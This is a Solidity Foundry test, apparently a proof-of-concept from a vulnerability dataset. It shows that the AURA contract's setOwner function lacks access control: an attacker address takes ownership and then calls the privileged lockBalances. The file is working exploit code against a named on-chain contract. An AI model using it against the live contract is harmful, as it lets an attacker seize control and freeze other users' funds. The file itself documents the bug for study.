// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0xcdcfc0f66c522fd086a1b725ea3c0eeb9f9e8814
// Bug: setOwner(address) has no access-control modifier, so any caller can set owner.
// Test: attacker calls setOwner(attacker), becomes owner() and can then call onlyOwner lockBalances().
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract AURA_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;

    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who);
        (ok, ret) = t.call(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (address));
    }

    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("AURA.sol:AURA");

    }

    function test_setOwner_attackerTakesOwnership() public {
        assertTrue(_a(abi.encodeWithSignature("owner()")) != attacker);
        (bool okBefore,) = _call(attacker, abi.encodeWithSignature("lockBalances()"));
        assertFalse(okBefore, "privileged call blocked before");
        (bool ok,) = _call(attacker, abi.encodeWithSignature("setOwner(address)", address(0xBAD)));
        assertTrue(ok, "unprivileged call to setOwner succeeds");
        assertEq(_a(abi.encodeWithSignature("owner()")), attacker, "attacker is now owner");
        (bool okAfter,) = _call(attacker, abi.encodeWithSignature("lockBalances()"));
        assertTrue(okAfter, "privileged call allowed after");
    }
}
